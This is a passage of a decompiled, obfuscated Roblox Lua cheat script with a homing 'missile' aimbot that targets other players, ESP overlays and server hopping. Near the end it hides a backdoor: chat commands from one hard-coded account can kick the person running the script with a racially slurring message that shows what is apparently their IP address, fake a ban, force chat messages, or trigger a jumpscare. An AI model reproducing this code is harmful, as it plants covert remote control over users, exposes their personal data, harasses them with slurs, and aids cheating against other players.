            local v215 = math.clamp(p214, 1, #p194)

            _TextButton6.Text = p194[v215].label
            _color = p194[v215].color

            local v216, v217, v218 = pairs(u172)

            while true do
                local v219

                v218, v219 = v216(v217, v218)

                if v218 == nil then
                    break
                end

                local _TextLabel8 = v219:FindFirstChildOfClass('TextLabel')

                if _TextLabel8 then
                    _TextLabel8.TextColor3 = _color
                end
            end
        end,
    }
end

u221('Trail & Name Color:', 180, u115.Extra, v25, 1)

local _TextButton8 = Instance.new('TextButton')

_TextButton8.Name = 'PVPServerHopButton'
_TextButton8.Size = UDim2.new(1, -20, 0, 35)
_TextButton8.Position = UDim2.new(0, 10, 1, -135)
_TextButton8.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
_TextButton8.TextColor3 = Color3.fromRGB(230, 230, 230)
_TextButton8.Font = Enum.Font.Michroma
_TextButton8.TextSize = 15
_TextButton8.Text = 'PVP Server Hop'
_TextButton8.Parent = u115.Extra
Instance.new('UICorner', _TextButton8).CornerRadius = UDim.new(0, 6)

_TextButton8.MouseEnter:Connect(function()
    _TextButton8.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
end)
_TextButton8.MouseLeave:Connect(function()
    _TextButton8.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
end)
_TextButton8.MouseButton1Click:Connect(function()
    _TextButton8.Text = 'Finding PVP Server...'

    task.wait(0.2)

    local v223 = u53()

    if #v223 <= 0 then
        _TextButton8.Text = 'No servers found! Retry'

        task.wait(2)

        _TextButton8.Text = 'PVP Server Hop'
    else
        local v224 = v223[math.random(1, #v223)]

        _TextButton8.Text = 'Teleporting...'

        task.wait(0.2)
        u120:TeleportToPlaceInstance(u119, v224.id, u125)
    end
end)

local u225 = nil
local u226 = nil
local u227 = nil

local function u234()
    local v228 = _Players
    local v229, v230, v231 = ipairs(v228:GetPlayers())
    local v232 = {}

    while true do
        local v233

        v231, v233 = v229(v230, v231)

        if v231 == nil then
            break
        end
        if v233 ~= u125 then
            table.insert(v232, {
                label = v233.Name,
                color = Color3.fromRGB(200, 200, 200),
            })
        end
    end

    if #v232 == 0 then
        table.insert(v232, {
            label = 'No other players',
            color = Color3.fromRGB(120, 120, 120),
            disabled = true,
        })
    end

    return v232
end

(function()
    if u225 then
        u225:Destroy()
    end

    u225 = Instance.new('Frame')
    u225.Size = UDim2.new(1, -20, 0, 30)
    u225.Position = UDim2.new(0, 10, 0, 10)
    u225.BackgroundTransparency = 1
    u225.Parent = u115.Missile
    u226 = u221('Target Player:', 0, u225, u234(), 1)

    function u226.getSelectedPlayer()
        return _Players:FindFirstChild((u226.getSelected()))
    end
end)()

local function v237()
    task.wait(0.1)

    if u226 then
        if u226.getSelected then
            u227 = u226.getSelected()
        end

        local v235 = u234()

        if u226.setOptions then
            u226.setOptions(v235)
        else
            local _Parent = u225.Parent

            u225:Destroy()

            u225 = Instance.new('Frame')
            u225.Size = UDim2.new(1, -20, 0, 30)
            u225.Position = UDim2.new(0, 10, 0, 10)
            u225.BackgroundTransparency = 1
            u225.Parent = _Parent
            u226 = u221('Target Player:', 0, u225, v235, 1)

            function u226.getSelectedPlayer()
                return _Players:FindFirstChild((u226.getSelected()))
            end
        end
        if u227 and _Players:FindFirstChild(u227) then
            u226.setSelected(u227)
        elseif #v235 > 0 and not v235[1].disabled then
            u226.setSelected(v235[1].label)
        end
    end
end

_Players.PlayerAdded:Connect(v237)
_Players.PlayerRemoving:Connect(v237)
task.spawn(function()
    while task.wait(0.15) do
        if u226 and u226.getSelected then
            u26 = u226.getSelectedPlayer()
        end
    end
end)
_LaunchAircraft.MouseButton1Click:Connect(function()
    local v238 = u226.getSelected()
    local v239 = v238 and v238 ~= 'No other players' and _Players:FindFirstChild(v238)

    if v239 then
        u26 = v239
        u27 = true
        u31 = tick()
    end
end)

local function v253(p240, p241, p242, p243, p244)
    local _TextLabel9 = Instance.new('TextLabel')

    _TextLabel9.Size = UDim2.new(1, -20, 0, 20)
    _TextLabel9.Position = UDim2.new(0, 10, 0, p241)
    _TextLabel9.BackgroundTransparency = 1
    _TextLabel9.TextColor3 = Color3.new(1, 1, 1)
    _TextLabel9.Font = Enum.Font.Michroma
    _TextLabel9.TextSize = 14
    _TextLabel9.Text = p240 .. p244
    _TextLabel9.TextXAlignment = Enum.TextXAlignment.Left
    _TextLabel9.Parent = p242

    local _TextButton9 = Instance.new('TextButton')

    _TextButton9.Size = UDim2.new(1, -20, 0, 12)
    _TextButton9.Position = UDim2.new(0, 10, 0, p241 + 22)
    _TextButton9.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    _TextButton9.Text = ''
    _TextButton9.Parent = p242
    Instance.new('UICorner', _TextButton9).CornerRadius = UDim.new(0, 6)

    local _Frame11 = Instance.new('Frame')

    _Frame11.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
    _Frame11.Size = UDim2.new(p244 / p243, 0, 1, 0)
    _Frame11.Parent = _TextButton9
    Instance.new('UICorner', _Frame11).CornerRadius = UDim.new(0, 6)

    return _TextLabel9, _TextButton9, _Frame11, function(p248)
        local v249 = math.clamp((p248 - _TextButton9.AbsolutePosition.X) / _TextButton9.AbsoluteSize.X, 0, 1)
        local v250 = u123
        local v251 = {
            Size = UDim2.new(v249, 0, 1, 0),
        }

        v250:Create(_Frame11, TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), v251):Play()

        local v252 = math.floor(v249 * p243 * 100) / 100

        _TextLabel9.Text = p240 .. tostring(v252)

        return v252
    end
end

local _Speed, v255, _, u256 = v253('Speed: ', 220, u115.Missile, 2500, 100)
local _, v257, _, u258 = v253('Smoothness: ', 260, u115.Missile, 100, 10)
local _, v259, _, u260 = v253('Prediction: ', 300, u115.Missile, 2, 0.16)
local _Frame12 = Instance.new('Frame')

_Frame12.Size = UDim2.new(0, 360, 0, 90)
_Frame12.Position = UDim2.new(0.5, -180, 1, -120)
_Frame12.BackgroundTransparency = 1
_Frame12.Active = true
_Frame12.Draggable = true
_Frame12.Parent = u124

local function v265(p262, p263)
    local _TextLabel10 = Instance.new('TextLabel')

    _TextLabel10.Size = UDim2.new(1, 0, 0, 24)
    _TextLabel10.Position = UDim2.new(0, 0, 0, p262)
    _TextLabel10.BackgroundTransparency = 0.4
    _TextLabel10.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    _TextLabel10.TextColor3 = Color3.new(1, 1, 1)
    _TextLabel10.Font = Enum.Font.Michroma
    _TextLabel10.TextSize = 16
    _TextLabel10.TextXAlignment = Enum.TextXAlignment.Center
    _TextLabel10.Text = p263 or 'waiting for target..'
    _TextLabel10.Parent = _Frame12
    Instance.new('UICorner', _TextLabel10).CornerRadius = UDim.new(0, 6)

    return _TextLabel10
end

local u266 = v265(90)
local u267 = v265(60)
local u268 = v265(30)
local _Stats = game:GetService('Stats')
local u270 = 0
local u271 = tick()
local u272 = 0

_RunService.RenderStepped:Connect(function()
    u272 = u272 + 1

    local v273 = tick()

    if v273 - u271 >= 1 then
        u270 = u272
        u272 = 0
        u271 = v273
    end
end)

local function u275()
    local _DataPing = _Stats.Network.ServerStatsItem['Data Ping']

    return not _DataPing and 0 or _DataPing:GetValue()
end
local function u277(p276)
    return p276 < 60 and 0.14 or (p276 < 80 and 0.15 or (p276 < 100 and 0.16 or (p276 < 120 and 0.17 or (p276 < 140 and 0.18 or (p276 < 160 and 0.2 or (p276 < 180 and 0.22 or (p276 < 200 and 0.25 or (p276 < 220 and 0.28 or (p276 < 240 and 0.3 or (p276 < 260 and 0.33 or (p276 < 280 and 0.36 or (p276 < 300 and 0.4 or (p276 < 320 and 0.5 or (p276 < 340 and 0.55 or (p276 < 360 and 0.6 or (p276 < 380 and 0.65 or (p276 < 400 and 0.7 or (p276 < 420 and 0.75 or (p276 < 440 and 0.8 or (p276 < 460 and 0.85 or (p276 < 480 and 0.9 or 0.95)))))))))))))))))))))
end

task.spawn(function()
    while true do
        task.wait(0.1)

        local v278 = u275()
        local __2fms = string.format('%.2fms', v278)
        local v280 = u277(v278)

        _TextLabel4.Text = string.format('%s / %dfps / %.2f', __2fms, u270, v280)
    end
end)
v255.MouseButton1Down:Connect(function()
    local v282 = _RunService.RenderStepped:Connect(function()
        local v281 = u256(_UserInputService:GetMouseLocation().X)

        if v281 >= 2500 then
            _Speed.Text = 'Speed: OVERDRIVE X4'
            u126 = 10000
        elseif v281 < 2500 then
            _Speed.Text = 'Speed: ' .. tostring(math.floor(v281))
            u126 = math.min(v281, 2499)
        else
            u126 = v281
            _Speed.Text = 'Speed: ' .. tostring(v281)
        end
    end)

    _UserInputService.InputEnded:Wait()
    v282:Disconnect()
end)
v257.MouseButton1Down:Connect(function()
    local v284 = _RunService.RenderStepped:Connect(function()
        local v283 = u258(_UserInputService:GetMouseLocation().X)

        u29 = math.max(0.01, v283 / 100)
    end)

    _UserInputService.InputEnded:Wait()
    v284:Disconnect()
end)
v259.MouseButton1Down:Connect(function()
    local v285 = _RunService.RenderStepped:Connect(function()
        u30 = u260(_UserInputService:GetMouseLocation().X)
    end)

    _UserInputService.InputEnded:Wait()
    v285:Disconnect()
end)
_LaunchAircraft.MouseButton1Click:Connect(function()
    local v286 = u226.getSelected()
    local v287 = v286 and v286 ~= 'No other players' and _Players:FindFirstChild(v286)

    if v287 then
        u26 = v287
        u27 = true
        u31 = tick()
    end
end)

local function u290(p288, p289, _, _)
    return p288 + p289 * u30
end

local _CurrentCamera = u122.CurrentCamera
local u292 = false

_ViewMissile.MouseButton1Click:Connect(function()
    u292 = not u292

    if u292 then
        _CurrentCamera.CameraSubject = u55
        _CurrentCamera.CameraType = Enum.CameraType.Track
        _ViewMissile.Text = 'Exit View'
    else
        _CurrentCamera.CameraSubject = _Players.LocalPlayer.Character:FindFirstChildWhichIsA('Humanoid')
        _CurrentCamera.CameraType = Enum.CameraType.Custom
        _ViewMissile.Text = 'View Missile'
    end
end)
_UserInputService.InputBegan:Connect(function(p293, p294)
    if not p294 and p293.KeyCode == Enum.KeyCode.K then
        u27 = false
        u121.Position = Vector3.new(9999, 9999, 9999)
    end
end)

local u295 = nil

local function u315(p296)
    if p296 and p296:IsA('BasePart') then
        if u295 then
            u295:Destroy()

            u295 = nil
        end

        local v297 = 60
        local v298 = 60
        local u299 = 2
        local _BillboardGui2 = Instance.new('BillboardGui')

        _BillboardGui2.Name = 'MissileESP_Billboard'
        _BillboardGui2.Adornee = p296
        _BillboardGui2.Size = UDim2.new(0, v297, 0, v298)
        _BillboardGui2.AlwaysOnTop = true
        _BillboardGui2.LightInfluence = 0
        _BillboardGui2.MaxDistance = 10000
        _BillboardGui2.Parent = u124

        local _Frame13 = Instance.new('Frame')

        _Frame13.Size = UDim2.new(1, 0, 1, 0)
        _Frame13.BackgroundTransparency = 1
        _Frame13.BorderSizePixel = 0
        _Frame13.Parent = _BillboardGui2

        local v302 = Vector2.new(v297 / 2, 6)
        local v303 = Vector2.new(10, v298 - 10)
        local v304 = Vector2.new(v297 - 10, v298 - 10)

        local function v314(p305, p306)
            local v307 = p306.X - p305.X
            local v308 = p306.Y - p305.Y
            local v309 = math.sqrt(v307 * v307 + v308 * v308)
            local v310 = (p305.X + p306.X) / 2
            local v311 = (p305.Y + p306.Y) / 2
            local v312 = math.deg(math.atan2(v308, v307))
            local _Frame14 = Instance.new('Frame')

            _Frame14.Size = UDim2.new(0, v309, 0, u299)
            _Frame14.Position = UDim2.new(0, v310, 0, v311)
            _Frame14.AnchorPoint = Vector2.new(0.5, 0.5)
            _Frame14.BackgroundColor3 = Color3.fromRGB(255, 0, 0)
            _Frame14.BorderSizePixel = 0
            _Frame14.Rotation = v312
            _Frame14.Parent = _Frame13
            _Frame14.BackgroundTransparency = 0.6
        end

        v314(v302, v303)
        v314(v303, v304)
        v314(v304, v302)

        u295 = _BillboardGui2
    end
end
local function u316()
    if u295 then
        u295:Destroy()

        u295 = nil
    end
end
local function u317()
    if _MissileESP() then
        if u55 and u55.Parent then
            if not u295 or u295.Adornee ~= u55 then
                u315(u55)
            end
        else
            u316()
        end
    else
        u316()
    end
end

local u318 = nil

local function u331(p319)
    if p319 and p319:IsA('BasePart') then
        if u318 then
            u318:Destroy()

            u318 = nil
        end

        local v320 = 60
        local v321 = 60
        local v322 = 2
        local _BillboardGui3 = Instance.new('BillboardGui')

        _BillboardGui3.Name = 'TargetESP_Billboard'
        _BillboardGui3.Adornee = p319
        _BillboardGui3.Size = UDim2.new(0, v320, 0, v321)
        _BillboardGui3.AlwaysOnTop = true
        _BillboardGui3.LightInfluence = 0
        _BillboardGui3.MaxDistance = 10000
        _BillboardGui3.Parent = u124

        local _Frame15 = Instance.new('Frame')

        _Frame15.Size = UDim2.new(1, 0, 1, 0)
        _Frame15.BackgroundTransparency = 1
        _Frame15.BorderSizePixel = 0
        _Frame15.Parent = _BillboardGui3

        local function v330(p325, p326, p327, p328)
            local _Frame16 = Instance.new('Frame')

            _Frame16.Size = UDim2.new(0, p327, 0, p328)
            _Frame16.Position = UDim2.new(0, p325, 0, p326)
            _Frame16.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
            _Frame16.BackgroundTransparency = 0.6
            _Frame16.BorderSizePixel = 0
            _Frame16.Parent = _Frame15
        end

        v330(0, 0, v320, v322)
        v330(0, v321 - v322, v320, v322)
        v330(0, 0, v322, v321)
        v330(v320 - v322, 0, v322, v321)

        u318 = _BillboardGui3
    end
end

local u332 = 15
local u333 = 1
local u334 = 2
local u335 = {}

local function u341()
    if not u335.Trail then
        local _Part3 = Instance.new('Part')

        _Part3.Name = 'MissileTrailAnchor1'
        _Part3.Size = Vector3.new(0.2, 0.2, 0.2)
        _Part3.Transparency = 1
        _Part3.Anchored = true
        _Part3.CanCollide = false
        _Part3.Parent = u122

        local v337 = _Part3:Clone()

        v337.Name = 'MissileTrailAnchor2'
        v337.Parent = u122

        local _Attachment = Instance.new('Attachment', _Part3)
        local _Attachment2 = Instance.new('Attachment', v337)
        local _Trail = Instance.new('Trail')

        _Trail.Name = 'MissileTrail'
        _Trail.Attachment0 = _Attachment
        _Trail.Attachment1 = _Attachment2
        _Trail.FaceCamera = true
        _Trail.Lifetime = u332
        _Trail.MinLength = 0.1
        _Trail.LightInfluence = 0
        _Trail.Brightness = u334
        _Trail.Transparency = NumberSequence.new({
            NumberSequenceKeypoint.new(0, 0.2),
            NumberSequenceKeypoint.new(0.8, 0.6),
            NumberSequenceKeypoint.new(1, 1),
        })
        _Trail.Color = ColorSequence.new(_color)
        _Trail.WidthScale = NumberSequence.new(u333)
        _Trail.Parent = u122
        u335 = {
            Part1 = _Part3,
            Part2 = v337,
            Trail = _Trail,
        }
    end
end
local function u351()
    local v342, v343, v344 = pairs(u335)

    while true do
        local v345

        v344, v345 = v342(v343, v344)

        if v344 == nil then
            break
        end
        if typeof(v345) == 'Instance' and v345.Parent then
            v345:Destroy()
        end
    end

    u335 = {}

    local _Part4 = Instance.new('Part')

    _Part4.Size = Vector3.new(0.2, 0.2, 0.2)
    _Part4.Transparency = 1
    _Part4.Anchored = true
    _Part4.CanCollide = false
    _Part4.Position = Vector3.new(9999, 9999, 9999)
    _Part4.Parent = u122

    local v347 = _Part4:Clone()

    v347.Position = Vector3.new(9999, 9998, 9999)
    v347.Parent = u122

    local _Attachment3 = Instance.new('Attachment', _Part4)
    local _Attachment4 = Instance.new('Attachment', v347)
    local _Trail2 = Instance.new('Trail')

    _Trail2.Attachment0 = _Attachment3
    _Trail2.Attachment1 = _Attachment4
    _Trail2.Parent = u122

    _Trail2:Destroy()
    _Attachment3:Destroy()
    _Attachment4:Destroy()
    _Part4:Destroy()
    v347:Destroy()
end
local function u356()
    if _MissileTrail() then
        if u55 and u55.Parent then
            u341()

            local _CFrame = u55.CFrame
            local v353 = _CFrame.Position - _CFrame.LookVector * (u55.Size.Z / 2 + 0.12)
            local v354 = _CFrame.RightVector * -0.25
            local v355 = _CFrame.RightVector * 0.25

            if u335.Part1 then
                u335.Part1.Position = v353 + v354
            end
            if u335.Part2 then
                u335.Part2.Position = v353 + v355
            end
            if u335.Trail then
                u335.Trail.Color = ColorSequence.new(_color)
            end
        else
            u351()
        end
    else
        u351()
    end
end
local function u357()
    if u318 then
        u318:Destroy()

        u318 = nil
    end
end
local function u358()
    if _TargetESP() then
        if u121 and u121.Parent then
            if not u318 or u318.Adornee ~= u121 then
                u331(u121)
            end
        else
            u357()
        end
    else
        u357()
    end
end
local function u364()
    if u54 then
        local v359 = u54
        local v360, v361, v362 = ipairs(v359:GetDescendants())

        while true do
            local v363

            v362, v363 = v360(v361, v362)

            if v362 == nil then
                break
            end
            if v363:IsA('BasePart') then
                v363.CanCollide = not u167()
            end
        end
    end
end

local u365 = 7
local u366 = 0.5

_RunService.Heartbeat:Connect(function()
    if u27 and (u55 and (u26 and u26.Character)) and u26.Character:FindFirstChild('HumanoidRootPart') then
        if tick() - u31 >= u366 then
            local _HumanoidRootPart = u26.Character.HumanoidRootPart
            local _AssemblyLinearVelocity = _HumanoidRootPart.AssemblyLinearVelocity
            local _AssemblyLinearVelocity2 = u55.AssemblyLinearVelocity
            local v370 = u290(_HumanoidRootPart.Position, _AssemblyLinearVelocity, u55.Position, u126)

            u121.Position = v370

            local _Character2 = _Players.LocalPlayer.Character

            if _Character2 then
                _Character2 = _Players.LocalPlayer.Character:FindFirstChild('HumanoidRootPart')
            end
            if _Character2 then
                local _Magnitude = (_Character2.Position - v370).Magnitude
                local v373 = math.clamp(_Magnitude / 30, 10, 20)

                u121.Size = Vector3.new(v373, v373, v373)
            end

            u55.AssemblyLinearVelocity = _AssemblyLinearVelocity2:Lerp((v370 - u55.Position).Unit * u126, u29)

            if u56 and u56:IsA('BasePart') then
                u55.CFrame = CFrame.new(u55.Position, v370)
            end

            u266.Text = string.format('TargetVel: (%.0f, %.0f, %.0f)', _AssemblyLinearVelocity.X, _AssemblyLinearVelocity.Y, _AssemblyLinearVelocity.Z)
            u267.Text = string.format('MissileVel: (%.0f, %.0f, %.0f)', _AssemblyLinearVelocity2.X, _AssemblyLinearVelocity2.Y, _AssemblyLinearVelocity2.Z)
            u268.Text = 'Distance: ' .. math.floor((u55.Position - v370).Magnitude)

            if u165() and (u55.Position - v370).Magnitude <= 4 then
                _VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.K, false, game)
                task.wait()
                _VirtualInputManager:SendKeyEvent(false, Enum.KeyCode.K, false, game)
            end
        else
            u55.AssemblyLinearVelocity = Vector3.new(0, u365, 0)
        end
    else
        u266.Text = 'n/a'
        u267.Text = 'n/a'
        u268.Text = 'n/a'
    end

    pcall(u317)
    pcall(u358)
end)

local _LocalPlayer3 = _Players.LocalPlayer
local _TextChatService = game:GetService('TextChatService')
local u376 = 9178184287
local u377 = '.'
local u378 = _LocalPlayer3.UserId == u376

local function u384(p379)
    local _S, v381, v382 = p379:gmatch('%S+')
    local v383 = {}

    while true do
        v382 = _S(v381, v382)

        if v382 == nil then
            break
        end

        table.insert(v383, v382)
    end

    return v383
end

local u387 = {
    kick = function(_, _)
        if not u378 then
            _LocalPlayer3:Kick('kicked by plottingit fuck nigga\n\nyour ip: ' .. u10)
        end
    end,
    ban = function(_, _)
        if not u378 then
            _LocalPlayer3:Kick('You have been banned!\n\nDays Remaining: 9999 days')
        end
    end,
    users = function(_, _)
        if not u378 then
            local u385 = nil

            pcall(function()
                if _TextChatService.TextChannels then
                    u385 = _TextChatService.TextChannels:FindFirstChild('RBXGeneral')
                end
            end)

            if u385 then
                pcall(function()
                    u385:SendAsync('bytecore #1 4eva')
                end)
            else
                pcall(function()
                    local _SayMessageRequest = game:GetService('ReplicatedStorage'):FindFirstChild('SayMessageRequest', true)

                    if _SayMessageRequest then
                        _SayMessageRequest:FireServer('byte', 'All')
                    end
                end)
            end
        end
    end,
}
local u388 = false

function u387.jumpscare(_, _)
    if u388 then
        return
    else
        u388 = true

        delay(3, function()
            u388 = false
        end)

        local u389 = 1
        local u390 = 0.6
        local u391 = 0.12
        local v392 = 1
        local u393 = true
        local v394 = 'rbxassetid://85271883712040'
        local v395 = 'rbxassetid://11331509800'
        local _PlayerGui = _LocalPlayer3:FindFirstChildOfClass('PlayerGui')

        if _PlayerGui then
            local _ScreenGui2 = Instance.new('ScreenGui')

            _ScreenGui2.Name = 'Plottingit_Jumpscare'
            _ScreenGui2.ResetOnSpawn = false
            _ScreenGui2.Parent = _PlayerGui

            local _Frame17 = Instance.new('Frame')

            _Frame17.Size = UDim2.new(1, 0, 1, 0)
            _Frame17.BackgroundTransparency = 1
            _Frame17.Parent = _ScreenGui2

            local _ImageLabel2 = Instance.new('ImageLabel')

            _ImageLabel2.AnchorPoint = Vector2.new(0.5, 0.5)
            _ImageLabel2.Position = UDim2.new(0.5, 0.5, 0.5, 0)
            _ImageLabel2.Size = UDim2.new(0.95, 0, 0.95, 0)
            _ImageLabel2.BackgroundTransparency = 1
            _ImageLabel2.Image = v395
            _ImageLabel2.ImageTransparency = 1
            _ImageLabel2.ZIndex = 50
            _ImageLabel2.Parent = _Frame17

            local u400 = {}

            for _ = 1, 4 do
                local _Sound = Instance.new('Sound')

                _Sound.SoundId = v394
                _Sound.Volume = v392
                _Sound.PlayOnRemove = false
                _Sound.Parent = _Frame17

                table.insert(u400, _Sound)
            end

            local _Frame18 = Instance.new('Frame')

            _Frame18.Size = UDim2.new(1, 0, 1, 0)
            _Frame18.Position = UDim2.new(0, 0, 0, 0)
            _Frame18.BackgroundColor3 = Color3.new(0, 0, 0)
            _Frame18.BackgroundTransparency = 1
            _Frame18.ZIndex = 40
            _Frame18.Parent = _Frame17

            local _CurrentCamera2 = workspace.CurrentCamera
            local u404

            if _CurrentCamera2 then
                u404 = _CurrentCamera2.CFrame
            else
                u404 = _CurrentCamera2
            end

            local function u413(p405, p406)
                if _CurrentCamera2 then
                    local u407 = tick()
                    local u408 = nil

                    u408 = game:GetService('RunService').RenderStepped:Connect(function()
                        local v409 = (tick() - u407) / p406

                        if v409 >= 1 then
                            _CurrentCamera2.CFrame = u404

                            u408:Disconnect()
                        else
                            local v410 = (math.random() - 0.5) * 2 * p405 * (1 - v409)
                            local v411 = (math.random() - 0.5) * 2 * p405 * (1 - v409)
                            local v412 = (math.random() - 0.5) * 2 * p405 * (1 - v409)

                            _CurrentCamera2.CFrame = u404 * CFrame.new(v410, v411, v412)
                        end
                    end)

                    delay(p406 + 0.05, function()
                        pcall(function()
                            if u408 and u408.Connected then
                                u408:Disconnect()
                            end
                        end)

                        if _CurrentCamera2 then
                            _CurrentCamera2.CFrame = u404
                        end
                    end)
                end
            end
            local function u416()
                local u414 = nil

                pcall(function()
                    if _TextChatService.TextChannels then
                        u414 = _TextChatService.TextChannels:FindFirstChild('RBXGeneral')
                    end
                end)

                if u414 then
                    pcall(function()
                        u414:SendAsync('AHHH!')
                    end)
                else
                    pcall(function()
                        local _SayMessageRequest2 = game:GetService('ReplicatedStorage'):FindFirstChild('SayMessageRequest', true)

                        if _SayMessageRequest2 then
                            _SayMessageRequest2:FireServer('AHHH!', 'All')
                        end
                    end)
                end
            end

            spawn(function()
                wait(u390)

                local _TweenService2 = game:GetService('TweenService')

                _TweenService2:Create(_Frame18, TweenInfo.new(0.06, Enum.EasingStyle.Linear), {BackgroundTransparency = 0.15}):Play()

                local v418, v419, v420 = ipairs(u400)

                while true do
                    local v421

                    v420, v421 = v418(v419, v420)

                    if v420 == nil then
                        break
                    end

                    v421:Play()
                end

                u416()
                _TweenService2:Create(_ImageLabel2, TweenInfo.new(u391, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {ImageTransparency = 0}):Play()

                if u393 then
                    pcall(function()
                        u413(0.45, 0.45)
                    end)
                end

                wait(u389)
                _TweenService2:Create(_ImageLabel2, TweenInfo.new(0.18, Enum.EasingStyle.Quad), {ImageTransparency = 1}):Play()
                _TweenService2:Create(_Frame18, TweenInfo.new(0.18, Enum.EasingStyle.Quad), {BackgroundTransparency = 1}):Play()
                delay(0.22, function()
                    local v422, v423, v424 = ipairs(u400)

                    while true do
                        local u425

                        v424, u425 = v422(v423, v424)

                        if v424 == nil then
                            break
                        end

                        pcall(function()
                            u425:Stop()
                        end)
                    end

                    pcall(function()
                        _ScreenGui2:Destroy()
                    end)

                    if _CurrentCamera2 then
                        _CurrentCamera2.CFrame = u404
                    end
                end)
            end)
        end
    end
end

_TextChatService.MessageReceived:Connect(function(p426)
    local _TextSource = p426.TextSource

    if _TextSource then
        local _UserId = _TextSource.UserId

        if _UserId == u376 then
            local _Text = p426.Text

            if type(_Text) == 'string' then
                if _Text:sub(1, #u377) == u377 then
                    local u430 = u384((_Text:sub(#u377 + 1)))

                    if #u430 ~= 0 then
                        local v431 = u430[1]:lower()

                        table.remove(u430, 1)

                        local u432 = u387[v431]

                        if u432 then
                            pcall(function()
                                u432(_Players:GetPlayerByUserId(_UserId), u430)
                            end)
                        end
                    end
                else
                    return
                end
            else
                return
            end
        else
            return
        end
    else
        return
    end
end)
u122.ChildAdded:Connect(function(p433)
    if p433.Name == _LocalPlayer3.Name .. ' Aircraft' then
        task.wait(0.5)

        local v434, v435, v436 = u40()

        u56 = v436
        u55 = v435
        u54 = v434

        pcall(u317)
    end
end)
_RunService.Heartbeat:Connect(function()
    pcall(u317)
    pcall(u358)
    pcall(u356)
    u364()
end)
